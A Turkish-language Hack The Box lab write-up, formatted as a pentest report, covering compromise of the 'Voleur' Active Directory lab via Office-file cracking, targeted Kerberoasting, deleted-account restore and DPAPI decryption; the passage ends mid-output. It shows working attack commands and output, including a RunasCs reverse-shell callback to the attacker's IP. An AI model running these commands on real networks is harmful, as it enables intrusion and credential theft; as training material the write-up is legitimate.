---
title: "Hack The Box — Voleur Writeup (CRTP Formatlı Pentest Raporu)"
date: "2026-12-11"
tags: ["Office Document Cracking", "Targeted Kerberoasting", "SPN Injection", "Deleted Object Restore", "DPAPI", "WSL", "NTDS.dit Offline Dump", "Pass-the-Hash", "CRTP"]
excerpt: "Başlangıç kimlik bilgileriyle erişilen bir SMB paylaşımındaki parola korumalı Excel dosyasının kırılmasıyla sızan servis hesabı parolaları; bir hesaba SPN enjekte edilerek yapılan Targeted Kerberoasting, silinmiş bir AD nesnesinin geri yüklenmesi, arşivlenmiş bir profildeki DPAPI korumalı kimlik bilgisinin çözülmesi, Windows Subsystem for Linux üzerinden bulunan NTDS.dit yedeğinin offline dökümü ve Pass-the-Hash ile Domain Controller'ın tam ele geçirilmesi."
read: "22 dk"
---

> Bu rapor, angajman sırasında toplanan gerçek komut/çıktı loglarından derlenmiştir. Hiçbir hash, payload veya çıktı kısaltılmamıştır; yalnızca gerçek yazım hataları (örn. yanlış kopyalanmış dosya adları) ve anlamsız tekrarlar kısaca not edilmiştir.

---

## 1. Executive Summary

Bu angajman, gerçek dünya pentestlerinde sık görüldüğü gibi **sınırlı yetkili bir başlangıç hesabıyla** (`ryan.naylor:HollowOct31Nyt`) başlatılmıştır. Hedef, `voleur.htb` Active Directory ortamıdır.

Saldırı zinciri, IT departmanı paylaşımında bulunan parola korumalı bir **Excel dosyasının** (`Access_Review.xlsx`) kırılmasıyla başlamıştır; bu dosyanın içeriği birden fazla servis hesabının **düz metin parolasını** ve kritik bir operasyonel notu (bir kullanıcının hesabının "silindiğini" belirten bir not) sızdırmıştır. Elde edilen bir servis hesabıyla (`svc_ldap`) yapılan BloodHound analizinde çeşitli ACL yolları görülmüş; bunlardan biri kullanılarak başka bir servis hesabına (`svc_winrm`) keyfi bir **SPN enjekte edilip** bu hesap **Targeted Kerberoasting** ile ele geçirilmiştir. Bu hesapla elde edilen erişimden sonra, **silinmiş görünen bir kullanıcı hesabı** (`todd.wolfe`) `bloodyAD` ile geri yüklenmiş; bu hesabın arşivlenmiş profilinde bulunan **DPAPI korumalı kimlik bilgisi** çözülerek üçüncü bir kullanıcının (`jeremy.combs`) parolası elde edilmiştir. Bu kullanıcının masaüstünde bulunan bir not ve bir **SSH private key**, Domain Controller'ın aslında bir **Windows Subsystem for Linux (WSL)** örneği barındırdığını ve burada **NTDS.dit, SYSTEM ve SECURITY** yedeklerinin bulunduğunu ortaya çıkarmıştır. Bu dosyalar indirilip offline olarak işlenerek domaindeki **tüm hesapların NTLM hash'leri** elde edilmiş; Administrator'ın hash'iyle yapılan **Pass-the-Hash** saldırısıyla Domain Controller'da tam kontrol sağlanmıştır.

**Kritiklik:** Kritik — zincir, ofis belgesi güvenliği, AD nesne yaşam döngüsü yönetimi (silinen hesaplar), DPAPI kimlik bilgisi saklama ve yedekleme dosyalarının erişim kontrolü gibi **birçok farklı güvenlik katmanındaki** zayıflıkları art arda istismar ederek Domain Admin'e ulaşıyor.

---

## 2. Scope & Target Bilgisi

| Alan | Değer |
|---|---|
| Hedef | `DC.voleur.htb` |
| IP | `10.129.232.130` |
| Domain | `voleur.htb` |
| Kritik Servisler | LDAP, SMB (yalnızca Kerberos — NTLM kapalı), WinRM (5985), SSH/WSL (2222) |
| Başlangıç Erişimi | `ryan.naylor:HollowOct31Nyt` (angajman kapsamında verilen) |

---

## 3. Attack Narrative (Saldırı Zinciri Özeti)

```text
[ryan.naylor:HollowOct31Nyt] (verilen başlangıç kimlik bilgisi, Kerberos-only auth)
      │ SMB → IT paylaşımı
      ▼
[Access_Review.xlsx] → office2john + john → football1 → msoffcrypto-tool ile çözüldü
      │
      ▼
[İçerik analizi] → svc_ldap:M1XyC9pW7qT5Vn, svc_iis parolası, Todd.Wolfe "silindi" notu
      │
      ▼
[svc_ldap ile BloodHound] → ACL yolları tespit edildi
      │ svc_winrm'e keyfi SPN enjekte edildi (bloodyAD)
      ▼
[Targeted Kerberoasting] → svc_winrm TGS hash'i alındı → hashcat → AFireInsidedeOzarctica980219afi
      │
      ▼
[svc_winrm — Kerberos ccache ile Evil-WinRM] → USER FLAG
      │ RunasCs.exe ile svc_ldap bağlamında reverse shell
      ▼
[bloodyAD restore] → silinmiş todd.wolfe hesabı geri yüklendi
      │
      ▼
[todd.wolfe arşivlenmiş profili] → DPAPI masterkey + credential blob indirildi
      │ impacket-dpapi ile çözüldü
      ▼
[jeremy.combs:qT3V9pLXyN7W4m] → Evil-WinRM
      │ Note.txt.txt + id_rsa bulundu (WSL backup ipucu)
      ▼
[SSH (2222) — svc_backup@WSL] → /mnt/c/IT/.../Backups → ntds.dit + SYSTEM + SECURITY
      │ scp ile indirildi
      ▼
[impacket-secretsdump (offline, -ntds)] → TÜM domain NTLM hash'leri
      │ Pass-the-Hash (Administrator)
      ▼
[nxc smb -x (wmiexec)] → ROOT FLAG
```

---

## 4. Findings & Evidence (Teknik Bulgular ve Kanıtlar)

### 4.1 Keşif

```bash
nmap -sV -sC -p- --min-rate 5000 10.129.232.130 -oN nmap.txt
```

```text
Starting Nmap 7.99 ( https://nmap.org ) at 2026-12-11 06:55 -0500
Nmap scan report for 10.129.232.130
Host is up (0.13s latency).
Not shown: 65515 filtered tcp ports (no-response)
PORT      STATE SERVICE       VERSION
53/tcp    open  domain        Simple DNS Plus
88/tcp    open  kerberos-sec  Microsoft Windows Kerberos (server time: 2026-12-11 19:55:32Z)
135/tcp   open  msrpc         Microsoft Windows RPC
139/tcp   open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp   open  ldap          Microsoft Windows Active Directory LDAP (Domain: voleur.htb, Site: Default-First-Site-Name)
445/tcp   open  microsoft-ds?
464/tcp   open  kpasswd5?
593/tcp   open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
636/tcp   open  tcpwrapped
2222/tcp  open  ssh           OpenSSH 8.2p1 Ubuntu 4ubuntu0.11 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|   3072 42:40:39:30:d6:fc:44:95:37:e1:9b:88:0b:a2:d7:71 (RSA)
|   256 ae:d9:c2:b8:7d:65:6f:58:c8:f4:ae:4f:e4:e8:cd:94 (ECDSA)
|_  256 53:ad:6b:6c:ca:ae:1b:40:44:71:52:95:29:b1:bb:c1 (ED25519)
3268/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: voleur.htb, Site: Default-First-Site-Name)
3269/tcp  open  tcpwrapped
5985/tcp  open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
9389/tcp  open  mc-nmf        .NET Message Framing
49664/tcp open  msrpc         Microsoft Windows RPC
49668/tcp open  msrpc         Microsoft Windows RPC
60525/tcp open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
60526/tcp open  msrpc         Microsoft Windows RPC
60528/tcp open  msrpc         Microsoft Windows RPC
60556/tcp open  msrpc         Microsoft Windows RPC
Service Info: Host: DC; OSs: Windows, Linux; CPE: cpe:/o:microsoft:windows, cpe:/o:linux:linux_kernel
```

**Erken ve kritik gözlem:** nmap'in `Service Info` satırı hem **Windows hem Linux** işletim sistemi tespiti yapmış. Standart bir Domain Controller'da bu beklenmez — bu, hedefte bir şekilde bir **Linux alt sistemi** (sonradan WSL olduğu anlaşılacak) barındığının ilk ipucu. Ayrıca `2222/tcp`'de standart dışı bir portta OpenSSH çalışıyor.

---

### 4.2 Bulgu #1 — Kerberos-Only Kimlik Doğrulama (NTLM Devre Dışı)

```bash
nxc smb dc.voleur.htb -u 'ryan.naylor' -p 'HollowOct31Nyt'
```
```text
SMB         10.129.232.130  445    DC               [*]  x64 (name:DC) (domain:voleur.htb) (signing:True) (SMBv1:None) (NTLM:False)
SMB         10.129.232.130  445    DC               [-] voleur.htb\ryan.naylor:HollowOct31Nyt STATUS_NOT_SUPPORTED
```

**Neden başarısız oldu:** Çıktıdaki `(NTLM:False)` anahtar bilgi — bu domain, **NTLM kimlik doğrulamasını tamamen devre dışı bırakmış**. Bu yüzden tüm araçlarla **Kerberos (`-k`)** kullanmamız gerekiyor; bu angajmanın baştan sona en belirleyici teknik detaylarından biri.

```bash
nxc smb dc.voleur.htb -u 'ryan.naylor' -p 'HollowOct31Nyt' -k
```
```text
SMB         dc.voleur.htb   445    dc               [+] voleur.htb\ryan.naylor:HollowOct31Nyt
```

```bash
nxc smb dc.voleur.htb -u 'ryan.naylor' -p 'HollowOct31Nyt' -k --shares
```
```text
Share           Permissions     Remark
-----           -----------     ------
ADMIN$                          Remote Admin
C$                              Default share
Finance
HR
IPC$            READ            Remote IPC
IT              READ
NETLOGON        READ            Logon server share
SYSVOL          READ            Logon server share
```

**Kerberos ticket al ve tüm sonraki işlemlerde kullan:**
```bash
impacket-getTGT voleur.htb/ryan.naylor:'HollowOct31Nyt'
```
```text
[*] Saving ticket in ryan.naylor.ccache
```
```bash
export KRB5CCNAME=ryan.naylor.ccache
```

```bash
impacket-smbclient -k -no-pass dc.voleur.htb
```
```text
Type help for list of commands
# shares
ADMIN$
C$
Finance
HR
IPC$
IT
NETLOGON
SYSVOL
```

---

### 4.3 Bulgu #2 — IT Paylaşımında Parola Korumalı Hassas Belge

```bash
nxc smb dc.voleur.htb -u 'ryan.naylor' -p 'HollowOct31Nyt' -k --share IT --get-file 'First-Line Support/Access_Review.xlsx' ./Access_Review.xlsx
```
```text
SMB         dc.voleur.htb   445    dc               [*] Copying "First-Line Support/Access_Review.xlsx" to "./Access_Review.xlsx"
SMB         dc.voleur.htb   445    dc               [+] File "First-Line Support/Access_Review.xlsx" was downloaded to "./Access_Review.xlsx"
```

Dosya parola korumalıydı; hash'ini çıkarıp kırdık:

```bash
office2john Access_Review.xlsx > xlsx_hash.txt
```
```bash
john --wordlist=/usr/share/wordlists/rockyou.txt xlsx_hash.txt
```
```text
Using default input encoding: UTF-8
Loaded 1 password hash (Office, 2007/2010/2013 [SHA1 256/256 AVX2 8x / SHA512 256/256 AVX2 4x AES])
Cost 1 (MS Office version) is 2013 for all loaded hashes
Cost 2 (iteration count) is 100000 for all loaded hashes
football1        (Access_Review.xlsx)
1g 0:00:00:03 DONE (2026-12-11 15:20) 0.3226g/s 258.1p/s 258.1c/s 258.1C/s football1..martha
```

**Kırılan parola:** `football1`

```bash
pip3 install msoffcrypto-tool --break-system-packages
msoffcrypto-tool Access_Review.xlsx -p football1 decrypted.xlsx
```

```bash
python3 -c "
import openpyxl
wb = openpyxl.load_workbook('decrypted.xlsx', data_only=True)
for sheet in wb.worksheets:
    print(f'--- Sheet: {sheet.title} ---')
    for row in sheet.iter_rows(values_only=True):
        print(row)
"
```

```text
--- Sheet: Access Review ---
('User', 'Job Title', 'Permissions', 'Notes')
('Ryan.Naylor', 'First-Line Support Technician', 'SMB', 'Has Kerberos Pre-Auth disabled temporarily to test legacy systems.')
('Marie.Bryant', 'First-Line Support Technician', 'SMB', None)
('Lacey.Miller', 'Second-Line Support Technician', 'Remote Management Users', None)
('Todd.Wolfe', 'Second-Line Support Technician', 'Remote Management Users', 'Leaver. Password was reset to NightT1meP1dg3on14 and account deleted.')
('Jeremy.Combs', 'Third-Line Support Technician', 'Remote Management Users.', 'Has access to Software folder.')
('Administrator', 'Administrator', 'Domain Admin', 'Not to be used for daily tasks!')
(None, None, None, None)
(None, None, None, None)
('Service Accounts', None, None, None)
('svc_backup', ' ', 'Windows Backup', 'Speak to Jeremy!')
('svc_ldap', None, 'LDAP Services', 'P/W - M1XyC9pW7qT5Vn')
('svc_iis', None, 'IIS Administration', 'P/W - N5pXyW1VqM7CZ8')
('svc_winrm', None, 'Remote Management ', 'Need to ask Lacey as she reset this recently.')
```

**Etki — tek bir dosyadan elde edilen kritik bilgiler:**
- `svc_ldap` parolası: **`M1XyC9pW7qT5Vn`**
- `svc_iis` parolası: **`N5pXyW1VqM7CZ8`**
- `Todd.Wolfe`'un "leaver" (işten ayrılmış) olduğu, parolasının `NightT1meP1dg3on14` olarak sıfırlandığı ve hesabının **silindiği** bilgisi — bu detay ilerleyen bir bulguda kritik olacak.
- `Ryan.Naylor`'ın Kerberos pre-auth'unun **geçici olarak** devre dışı bırakıldığı notu.

**Doğrulama denemesi — AS-REP Roasting (başarısız, beklenen sonuç):**
```bash
impacket-GetNPUsers voleur.htb/ -dc-ip 10.129.232.130 -request -usersfile <(echo "Ryan.Naylor")
```
```text
[-] User Ryan.Naylor doesn't have UF_DONT_REQUIRE_PREAUTH set
```

**Neden başarısız:** Not muhtemelen **güncelliğini yitirmiş** — "geçici" olarak kapatılan pre-auth, test süreci bittiğinde tekrar etkinleştirilmiş olmalı. Bu, belgedeki bilginin anlık bir durumu değil, geçmişte bir noktayı yansıttığını gösteriyor; her ACL/ayar bulgusunun güncelliğinin ayrıca doğrulanması gerektiğine iyi bir örnek.

---

### 4.4 Bulgu #3 — BloodHound ile ACL Analizi

```bash
nxc ldap dc.voleur.htb -u 'svc_ldap' -p 'M1XyC9pW7qT5Vn' -k --bloodhound -c All --dns-server 10.129.232.130
```
```text
LDAP        dc.voleur.htb   389    DC               [+] voleur.htb\svc_ldap:M1XyC9pW7qT5Vn
LDAP        dc.voleur.htb   389    DC               Resolved collection methods: dcom, group, rdp, objectprops, psremote, session, trusts, acl, localadmin, container
LDAP        dc.voleur.htb   389    DC               Done in 0M 27S
LDAP        dc.voleur.htb   389    DC               Compressing output into /root/.nxc/logs/DC_dc.voleur.htb_2026-12-11_152554_bloodhound.zip
```

BloodHound verisinde dikkat çeken ACL bulgusu:

> **`Ryan.Naylor`, `Domain Admins`, `Administrators` ve `Enterprise Admins` grupları üzerinde `GenericAll` yetkisine sahip.**

**Neden bu yol doğrudan kullanılmadı:** Teorik olarak `GenericAll` ile `ryan.naylor`'ı doğrudan `Domain Admins`'e eklemek mümkün görünüyor. Ancak **`Domain Admins`** gibi yerleşik, korumalı güvenlik grupları **AdminSDHolder/SDProp** mekanizmasıyla korunur — bu mekanizma periyodik olarak (varsayılan ~60 dakikada bir) bu tür grupların ACL'lerini "doğru" (korumalı) şablona göre **sıfırlar**. Bu, ACL'de görünen bu hakkın pratikte güvenilir/kalıcı bir yol olmayabileceği anlamına gelir. Bu yüzden angajmanda, `svc_ldap` kimlik bilgisiyle erişilebilen **ikinci bir ACL yolu** (bir servis hesabına SPN ekleme hakkı) tercih edildi — aşağıda detaylandırılıyor.

---

### 4.5 Bulgu #4 — Targeted Kerberoasting (SPN Enjeksiyonu)

`svc_ldap`'ın, normalde SPN'si olmayan `svc_winrm` hesabının `servicePrincipalName` özniteliğini değiştirebildiği (GenericWrite benzeri bir hak) tespit edildi. Bu, bir kullanıcıya **SPN'si olmasa bile** Kerberoasting uygulamamızı sağlayan **Targeted Kerberoasting** tekniğinin anahtarı.

**Adım 1 - `svc_winrm`'e keyfi bir SPN ata:**
```bash
bloodyad --host dc.voleur.htb -d voleur.htb -u 'svc_ldap' -k ccache=svc_ldap.ccache set object 'svc_winrm' servicePrincipalName -v 'http/coffee'
```
```text
[+] svc_winrm's servicePrincipalName has been updated
```

**Neden `http/coffee` gibi anlamsız bir SPN değeri yeterli:** Kerberoasting için SPN'in gerçek bir servise karşılık gelmesi gerekmiyor; KDC, herhangi bir SPN için TGS bileti verir — önemli olan hesabın **bir** SPN'e sahip olması.

**Adım 2 - Artık SPN'si olan `svc_winrm`'i Kerberoast et:**
```bash
nxc ldap dc.voleur.htb -u 'svc_ldap' -p 'M1XyC9pW7qT5Vn' -k --kerberoasting kerberoastables.txt --dns-server 10.129.232.130
```
```text
LDAP        dc.voleur.htb   389    DC               [+] voleur.htb\svc_ldap:M1XyC9pW7qT5Vn
LDAP        dc.voleur.htb   389    DC               [*] Skipping disabled account: krbtgt
LDAP        dc.voleur.htb   389    DC               [*] Total of records returned 1
LDAP        dc.voleur.htb   389    DC               [*] sAMAccountName: svc_winrm, memberOf: CN=Remote Management Users,CN=Builtin,DC=voleur,DC=htb, pwdLastSet: 2025-01-31 04:10:12.398769, lastLogon: 2025-01-29 10:07:32.711487
LDAP        dc.voleur.htb   389    DC               $krb5tgs$23$*svc_winrm$VOLEUR.HTB$voleur.htb\svc_winrm*$ec61526a617c4fbb4d6121244dc92657$55d1c4c25f9365addeca546ded11ba32d4cb369d8b4354465bc104d27a06aba9d95b9c4d797c51cdbb458966bcac64895be7a385679d5890095567142370c78600f4cf1043f02836bd3f9ff452536f69fc0bab38be30eced97e60aed5c989cf6ed484a4c853585fd4a36bfcdf90895ae77ad6c402eed394e7cdee6fe0ccea3217e26b0e25fdbf293b5db5cd27d634e7810cbe6308b297225a5d1b39de5c54ba897226ef9f7bbc71fece3212ffc09359868e38cba2cc23a91eb4fd4bb00942fb9d5569f12dfd510e25e87932fa5608cf0881880b71dbb0b2e5f7a424094d099f2f9cf6ac78997c45f6f027fafbe06b9527b777d02e012eb384331c77bf1a07b1e1c2ae0a9b7d75d7cc470e4346fd7d306b984d5a5b3b90b71c520513a6992fb254c14976fefccd88ebae4fe0fe0214a536a979bd2392ed5285a578983fbe26dcef07a0dfb184d856763e99ed1c1a9f5025e55f5f4aa47f875a8313e56be00ef7a02b57631b5e1eee6c41a8533226bc271b9871042dc6cc919b17db52cb3e7ad03762fc4dac46a6dbadad0c1616a5be26232cf50d28fc1919d770635e8013549e9daedc72b93d84ca8fe56e9331ef9dbf6758dac1cbcee37b33a0833eedc68f9c0791cc584535e5488ec99c05537d06775a4c0ea092fc85cb39a8dfec2c7c1fdf8829b01a0f76fd373a5fad7a73f1457ba94b571d605b0b439aef77c540794dbdc9ace131be5487a24f3ec230d909b3c210cc95154a90b83f85e82f2147eb02726b389fb1cf524d3085f3427c6b18762dcbb9f6a809cd32e750daf0fe9fc7cc2ec331074cde3e3e6c108e72022b1898fc603ab9b8fd003b87cd782f5a5cc18caf6f1ee14697f35e1a9fa701a7d92aa99404a15bc0df4fc69114aefbae82a895486a15a34e346e4f0b34bdce604b94177db13b92889f531f68094d1b5c41d669ca73ddf7b2679798bedb420e665b4a199576a78f34b7d7b96639557572bdd01aed3219a5561a5ff8b336422aec477992d615593ab3e6ab8d8be987f51b7bd9f3d6ef46afe88581c339b25c91aaf5346621598fb5c4022250f6700bbee2a985193549565851cc2b69c447db31596411c1cd4cc80ecfc0c6f05b3650b17c83837fe170baf01308d329637b5ed0115bdbe0c57403ec0059d6c8bbc853c6f4f67ce009f9987183d944512dcde1a96fe739409169e044f3b23149995517c5d942e918c2612d4fb640b5825b705491450b00b3102fab250977b6e24ad5e5f0303c1e040cbdd5f68aaee1f1537fa57dd45ca335b58f35942bcfee989c6df6c31af8b7c6eb5e6236ca2c0b59af2baf62844c733d45df1722ceeaa75a3b05b1368f558ba9e3f599953c013d6b5dc4dda7507995b9e3d312240a753e0359a28215edc268b9083ecda180bd57d8db08ae35339936b6b48755c751f33abee5d5b27c0ef85db6f3692d111b59952899c5cef6d47f9a3c0960668f7
```

**Adım 3 - Kır:**
```bash
hashcat -m 13100 kerberoastables.txt /usr/share/wordlists/rockyou.txt
```
```text
$krb5tgs$23$*svc_winrm$VOLEUR.HTB$voleur.htb\svc_winrm*$ec61526a617c4fbb4d6121244dc92657$55d1c4c25f9365addeca546ded11ba32d4cb369d8b4354465bc104d27a06aba9d95b9c4d797c51cdbb458966bcac64895be7a385679d5890095567142370c78600f4cf1043f02836bd3f9ff452536f69fc0bab38be30eced97e60aed5c989cf6ed484a4c853585fd4a36bfcdf90895ae77ad6c402eed394e7cdee6fe0ccea3217e26b0e25fdbf293b5db5cd27d634e7810cbe6308b297225a5d1b39de5c54ba897226ef9f7bbc71fece3212ffc09359868e38cba2cc23a91eb4fd4bb00942fb9d5569f12dfd510e25e87932fa5608cf0881880b71dbb0b2e5f7a424094d099f2f9cf6ac78997c45f6f027fafbe06b9527b777d02e012eb384331c77bf1a07b1e1c2ae0a9b7d75d7cc470e4346fd7d306b984d5a5b3b90b71c520513a6992fb254c14976fefccd88ebae4fe0fe0214a536a979bd2392ed5285a578983fbe26dcef07a0dfb184d856763e99ed1c1a9f5025e55f5f4aa47f875a8313e56be00ef7a02b57631b5e1eee6c41a8533226bc271b9871042dc6cc919b17db52cb3e7ad03762fc4dac46a6dbadad0c1616a5be26232cf50d28fc1919d770635e8013549e9daedc72b93d84ca8fe56e9331ef9dbf6758dac1cbcee37b33a0833eedc68f9c0791cc584535e5488ec99c05537d06775a4c0ea092fc85cb39a8dfec2c7c1fdf8829b01a0f76fd373a5fad7a73f1457ba94b571d605b0b439aef77c540794dbdc9ace131be5487a24f3ec230d909b3c210cc95154a90b83f85e82f2147eb02726b389fb1cf524d3085f3427c6b18762dcbb9f6a809cd32e750daf0fe9fc7cc2ec331074cde3e3e6c108e72022b1898fc603ab9b8fd003b87cd782f5a5cc18caf6f1ee14697f35e1a9fa701a7d92aa99404a15bc0df4fc69114aefbae82a895486a15a34e346e4f0b34bdce604b94177db13b92889f531f68094d1b5c41d669ca73ddf7b2679798bedb420e665b4a199576a78f34b7d7b96639557572bdd01aed3219a5561a5ff8b336422aec477992d615593ab3e6ab8d8be987f51b7bd9f3d6ef46afe88581c339b25c91aaf5346621598fb5c4022250f6700bbee2a985193549565851cc2b69c447db31596411c1cd4cc80ecfc0c6f05b3650b17c83837fe170baf01308d329637b5ed0115bdbe0c57403ec0059d6c8bbc853c6f4f67ce009f9987183d944512dcde1a96fe739409169e044f3b23149995517c5d942e918c2612d4fb640b5825b705491450b00b3102fab250977b6e24ad5e5f0303c1e040cbdd5f68aaee1f1537fa57dd45ca335b58f35942bcfee989c6df6c31af8b7c6eb5e6236ca2c0b59af2baf62844c733d45df1722ceeaa75a3b05b1368f558ba9e3f599953c013d6b5dc4dda7507995b9e3d312240a753e0359a28215edc268b9083ecda180bd57d8db08ae35339936b6b48755c751f33abee5d5b27c0ef85db6f3692d111b59952899c5cef6d47f9a3c0960668f7:AFireInsidedeOzarctica980219afi

Session..........: hashcat
Status...........: Cracked
Hash.Mode........: 13100 (Kerberos 5, etype 23, TGS-REP)
Recovered........: 1/1 (100.00%) Digests (total), 1/1 (100.00%) Digests (new)
```

**Kırılan parola:** `svc_winrm:AFireInsidedeOzarctica980219afi`

---

### 4.6 İlk Erişim ve User Flag

```bash
impacket-getTGT voleur.htb/svc_winrm:'AFireInsidedeOzarctica980219afi'
export KRB5CCNAME=svc_winrm.ccache
```
```text
[*] Saving ticket in svc_winrm.ccache
```

**Kerberos realm yapılandırması (`/etc/krb5.conf`):**
```ini
[libdefaults]
    default_realm = VOLEUR.HTB
    dns_lookup_realm = false
    dns_lookup_kdc = false
    ticket_lifetime = 24h
    forwardable = yes

[realms]
    VOLEUR.HTB = {
        kdc = 10.129.232.130
        admin_server = 10.129.232.130
    }

[domain_realm]
    .voleur.htb = VOLEUR.HTB
    voleur.htb = VOLEUR.HTB
```

**Neden bu dosya gerekli:** `evil-winrm`'in Kerberos modu (`-r` ile realm belirtme), sistemin `krb5.conf` dosyasından KDC adresini ve realm bilgisini okuyor; bu dosya olmadan Kerberos işlemleri hangi KDC'ye soracağını bilemiyor.

```bash
klist
```
```text
Ticket cache: FILE:svc_winrm.ccache
Default principal: svc_winrm@VOLEUR.HTB

Valid starting       Expires              Service principal
12/11/2026 15:35:10  12/12/2026 01:35:10  krbtgt/VOLEUR.HTB@VOLEUR.HTB
	renew until 12/12/2026 15:35:10
```

```bash
evil-winrm -i dc.voleur.htb -r voleur.htb
```
```text
Evil-WinRM shell v3.9
Info: Establishing connection to remote endpoint
*Evil-WinRM* PS C:\Users\svc_winrm\Documents> cd ../Desktop
*Evil-WinRM* PS C:\Users\svc_winrm\Desktop> ls

    Directory: C:\Users\svc_winrm\Desktop

Mode                 LastWriteTime         Length Name
----                 -------------         ------ ----
-a----         1/29/2025   7:07 AM           2312 Microsoft Edge.lnk
-ar---        12/11/2026  11:54 AM             34 user.txt

*Evil-WinRM* PS C:\Users\svc_winrm\Desktop> cat user.txt
f90e3f90b23ddf5964cad9fbdc918aea
```

---

### 4.7 Bulgu #5 — RunasCs ile svc_ldap Bağlamında Shell

```powershell
cd C:\ProgramData
ls
```
```text
    Directory: C:\ProgramData

Mode                 LastWriteTime         Length Name
----                 -------------         ------ ----
-a----        12/11/2026  12:43 PM          51712 RunasCs.exe
```

**İlk deneme — UAC bypass bayrağıyla (başarısız):**
```powershell
C:\ProgramData\RunasCs.exe svc_ldap M1XyC9pW7qT5Vn "powershell -r 10.10.14.24:443" --bypass-uac
```
```text
[-] RunasCsException: CreateProcessWithLogonWUacBypass failed with error code: Access is denied
```

**Çözüm — bypass-uac bayrağı olmadan (session 0, sınırlı token ile yeterli):**
```powershell
.\RunasCs.exe svc_ldap M1XyC9pW7qT5Vn powershell -r 10.10.14.24:443
```
```text
[*] Warning: The logon for user 'svc_ldap' is limited. Use the flag combination --bypass-uac and --logon-type '8' to obtain a more privileged token.
[+] Running in session 0 with process function CreateProcessWithLogonW()
[+] Using Station\Desktop: Service-0x0-1fe3fc$\Default
[+] Async process 'C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe' with pid 3568 created in background.
```

```bash
rlwrap nc -lvnp 443
```
```text
listening on [any] 443 ...
connect to [10.10.14.24] from (UNKNOWN) [10.129.232.130] 62672
Windows PowerShell
Copyright (C) Microsoft Corporation. All rights reserved.

PS C:\Windows\system32>
```

**Neden `--bypass-uac` olmadan çalıştı:** `svc_ldap`'ın parolasını zaten bildiğimiz ve işimiz UAC-elevated bir token'a değil, sadece `svc_ldap`'ın **AD yazma haklarını** kullanabileceğimiz herhangi bir işlem bağlamına ihtiyaç duyduğumuzdan, sınırlı (filtered) bir token bile yeterli oldu.

---

### 4.8 Bulgu #6 — Silinmiş AD Nesnesinin Geri Yüklenmesi (Todd.Wolfe)

Access_Review.xlsx'teki not, `Todd.Wolfe`'un hesabının **silindiğini** söylüyordu. `svc_ldap`'ın AD üzerindeki (muhtemelen Deleted Objects container'ı üzerinde) yazma/geri yükleme hakkını kullanarak bu hesabı geri getirdik:

```bash
bloodyad --host dc.voleur.htb -d voleur.htb -u 'svc_ldap' -k set restore 'S-1-5-21-3927696377-1337352550-2781715495-1110'
```

**Doğrulama — Todd.Wolfe'un eski parolası hâlâ geçerli mi?**
```bash
nxc smb dc.voleur.htb -u 'todd.wolfe' -p 'NightT1meP1dg3on14' -k
```
```text
SMB         dc.voleur.htb   445    dc               [+] voleur.htb\todd.wolfe:NightT1meP1dg3on14
```

**Etki:** Hesap başarıyla geri yüklendi ve xlsx'te sızdırılan parola (`NightT1meP1dg3on14`) hâlâ geçerli — çünkü AD'de bir nesne "silindiğinde" (tombstone/geri alınabilir silme), özniteliklerinin çoğu (parola hash'i dahil) korunur.

**Neden önemli:** Bir hesabın "silinmesi", onun Active Directory'de gerçekten yok olduğu anlamına gelmiyor — geri yükleme hakkı olan biri için bu sadece geçici bir durum. `Todd.Wolfe`'un **arşivlenmiş profiline** erişim bu geri yüklemeyle mümkün hale geldi.

---

### 4.9 Bulgu #7 — DPAPI ile Arşivlenmiş Kimlik Bilgisinin Çözülmesi

`IT` paylaşımındaki `Second-Line Support\Archived Users\todd.wolfe\` altında, kullanıcının eski profilinin **DPAPI** (Data Protection API) dosyaları bulundu:

```bash
nxc smb dc.voleur.htb -u 'todd.wolfe' -p 'NightT1meP1dg3on14' -k --share IT --get-file 'Second-Line Support\Archived Users\todd.wolfe\AppData\Roaming\Microsoft\Protect\S-1-5-21-3927696377-1337352550-2781715495-1110\08949382-134f-4c63-b93c-ce52efc0aa88' ./08949382-134f-4c63-b93c-ce52efc0aa88
```
```text
SMB         dc.voleur.htb   445    dc               [+] File "...08949382-134f-4c63-b93c-ce52efc0aa88" was downloaded to "./08949382-134f-4c63-b93c-ce52efc0aa88"
```

```bash
nxc smb dc.voleur.htb -u 'todd.wolfe' -p 'NightT1meP1dg3on14' -k --share IT --get-file 'Second-Line Support\Archived Users\todd.wolfe\AppData\Roaming\Microsoft\Credentials\772275FAD58525253490A9B0039791D3' ./772275FAD58525253490A9B0039791D3
```
```text
SMB         dc.voleur.htb   445    dc               [+] File "...772275FAD58525253490A9B0039791D3" was downloaded to "./772275FAD58525253490A9B0039791D3"
```

**Neden bu iki dosya birlikte gerekiyor:** DPAPI'de her kullanıcı profili için bir **masterkey** dosyası (kullanıcının parolasıyla şifreli) ve bu masterkey ile şifrelenmiş ayrı **credential** dosyaları (Windows Credential Manager'daki kayıtlı kimlik bilgileri) bulunur. Önce masterkey'i çözüp gerçek AES anahtarını elde etmemiz, sonra bu anahtarla credential dosyasını çözmemiz gerekiyor.

**Adım 1 - Masterkey'i `todd.wolfe`'un parolasıyla çöz:**
```bash
impacket-dpapi masterkey -file 08949382-134f-4c63-b93c-ce52efc0aa88 -sid S-1-5-21-3927696377-1337352550-2781715495-1110 -password NightT1meP1dg3on14
```
```text
[MASTERKEYFILE]
Version     :        2 (2)
Guid        : 08949382-134f-4c63-b93c-ce52efc0aa88
Flags       :        0 (0)
Policy      :        0 (0)
MasterKeyLen: 00000088 (136)
BackupKeyLen: 00000068 (104)
CredHistLen : 00000000 (0)
DomainKeyLen: 00000174 (372)

Decrypted key with User Key (MD4 protected)
Decrypted key: 0xd2832547d1d5e0a01ef271ede2d299248d1cb0320061fd5355fea2907f9cf879d10c9f329c77c4fd0b9bf83a9e240ce2b8a9dfb92a0d15969ccae6f550650a83
```

**Adım 2 - Bu anahtarla credential dosyasını çöz:**
```bash
impacket-dpapi credential -file 772275FAD58525253490A9B0039791D3 -key 0xd2832547d1d5e0a01ef271ede2d299248d1cb0320061fd5355fea2907f9cf879d10c9f329c77c4fd0b9bf83a9e240ce2b8a9dfb92a0d15969ccae6f550650a83
```
```text
[CREDENTIAL]
LastWritten : 2025-01-29 12:55:19+00:00
